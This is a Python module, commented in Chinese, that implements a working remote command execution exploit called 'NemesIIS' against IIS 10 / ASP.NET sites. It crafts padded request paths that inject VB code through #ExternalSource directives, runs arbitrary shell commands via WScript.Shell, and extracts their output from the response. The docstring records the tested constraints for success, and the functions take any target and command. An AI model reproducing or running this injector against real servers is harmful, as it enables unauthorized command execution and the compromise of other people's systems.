# -*- coding: utf-8 -*-
"""实测可用的 NemesIIS 代码注入器。

2026-12-10 在本机真实 IIS 10 + .NET 4.8.1(4.8.10002) 上打通。约束全部来自实测：

1. 站点必须 debug="false"。debug="true" 时 ASP.NET 会额外生成
   #ExternalChecksum("文件",guid,hash) 行，它要求三个字符串参数，注入串会把
   第二个参数变成整数，直接 BC30217 —— 这条链在 debug 模式下无解。
2. 解码后的物理路径长度必须落在 259 < L < 约 295。
   小于 259 走 IsSuspiciousPhysicalPath 的严格校验被判可疑；超过 295 被 HTTP.sys 拒绝。
3. 代码里不能出现正斜杠，否则会把文件名结构切碎导致 404。需要 /c 时用 Chr(47) 拼接。
4. VB 编译器认 U+201C/U+201D 作字符串定界符，成对使用才安全。
5. 必须保留 #End ExternalSource，否则 BC30580（指令不能嵌套）。
6. 代码里不要再做额外的字符串拼接（例如加输出围栏）。实测 `“A”+expr+“B”` 这种
   形态会让整个路径被判可疑而 404，只能让 Response.Write 直接输出单个表达式。

注入结构：
    /A” ,1) <U+2028> #End ExternalSource <U+2028> <代码> <U+2028> #ExternalSource( “BBB…B/.../<页面>
物理路径归一化后落回 webroot，页面照常编译，我们的代码在 #ExternalSource 块里执行。
由于代码在 __BuildControlTree 最开头执行，命令回显一定出现在响应正文最前面，
因此用"正常页面"作基线、取基线之前的那一段即可拿到输出。
"""

import re
from urllib.parse import quote

from .payload import build_request, send_raw, parse_response

U2028 = "\u2028"
LQ, RQ = "\u201c", "\u201d"

MIN_LEN, MAX_LEN = 259, 295


def build_code(cmd):
    """生成执行 cmd 并输出 stdout 的单条 VB 语句（不做任何额外拼接）。"""
    if "/" in cmd:
        raise ValueError("命令中不能包含正斜杠，请换等价写法或改用 Chr(47) 拼接")
    return ("Response.Write(CreateObject(%sWScript.Shell%s)"
            ".Exec(%s%s%s).StdOut.ReadAll)" % (LQ, RQ, LQ, cmd, RQ))


def build_path(code, page="Default.aspx", webroot_len=18):
    """按实测窗口把注入段和目标页面拼成完整请求路径。"""
    fixed = webroot_len + 1 + 5 + len(page)   # webroot + "/" + seg + "/.../" + page
    seg_head = "A" + RQ + ",1)" + U2028 + "#End ExternalSource" + U2028
    seg_tail = U2028 + "#ExternalSource(" + LQ
    base = len(seg_head) + len(code) + len(seg_tail)
    room = (MIN_LEN + MAX_LEN) // 2 - fixed - base
    if room < 4:
        raise ValueError("代码过长，填充位剩余 %d，超出 HTTP.sys 长度上限" % room)
    seg = seg_head + code + seg_tail + "B" * room
    return "/" + quote(seg, safe=",") + "/.../" + page


def fetch(target, path, timeout=25.0):
    """发一次原始请求，返回 (状态码, 正文文本)。"""
    host, port, tls, raw = build_request(target, path)
    resp = parse_response(send_raw(host, port, tls, raw, timeout))
    return resp.get("code") or 0, (resp.get("body") or b"").decode("utf-8", "ignore")


def strip_tags(text):
    text = re.sub(r"<(script|style)[^>]*>.*?</\1>", " ", text, flags=re.S | re.I)
    text = re.sub(r"<[^>]+>", "", text)
    return text


def split_output(body, baseline):
    """命令回显在正文最前面，页面自身内容以基线开头，据此切出回显。"""
    probe_text = strip_tags(baseline).strip()
    if not probe_text:
        return None
    key = probe_text[:60]
    idx = body.find(key)
    if idx <= 0:
        return None
    head = strip_tags(body[:idx]).strip()
    # 同一段会渲染两遍（__BuildControlTree 与 __RenderControl 各一次），去掉重复的后半节
    lines = [ln for ln in head.splitlines() if ln.strip()]
    half = len(lines) // 2
    if half and lines[:half] == lines[half:]:
        lines = lines[:half]
    return "\n".join(lines) or None


def execute(target, cmd, page="Default.aspx", timeout=25.0):
    """在目标上执行一条命令。

    返回 (是否成功, 回显或错误说明, 元信息)，元信息含 page / path / code，
    便于上层把"打到哪条路径、什么状态"原样呈现给用户。
    """
    meta = {"page": page, "path": "", "code": 0}
    try:
        code = build_code(cmd)
        path = build_path(code, page)
        meta["path"] = path
    except ValueError as exc:
        return False, str(exc), meta

    base_code, base_body = fetch(target, "/" + page, timeout)
    if base_code != 200:
        return (False, "目标页 %s 不可访问（HTTP %d），无法作为注入宿主"
                % (page, base_code), meta)

    try:
        inj_code, inj_body = fetch(target, path, timeout)
    except OSError as exc:
        return False, "连接失败：%s" % exc, meta
    meta["code"] = inj_code

    out = split_output(inj_body, base_body)
    if out:
        return True, out, meta

    if inj_code == 404:
        hint = "404：目标页不存在，或 debug=\"true\" 改变了路径结构"
    elif inj_code == 400:
        hint = "400：物理路径超长，被 HTTP.sys 拒绝"
    elif "BC30217" in inj_body:
        hint = "BC30217：站点开着 debug=\"true\"，存在 #ExternalChecksum 行"
    elif "BC30580" in inj_body:
        hint = "BC30580：#ExternalSource 嵌套，检查是否保留了 #End ExternalSource"
    elif "BC" in inj_body:
        m = re.search(r"(BC\d{5})", inj_body)
        hint = "编译失败 %s" % (m.group(1) if m else "BCxxxxx")
    elif inj_code == 200:
        hint = "HTTP 200 但未取到输出，可能命令无回显"
    else:
        hint = "HTTP %d，未取到输出" % inj_code
    return False, hint, meta
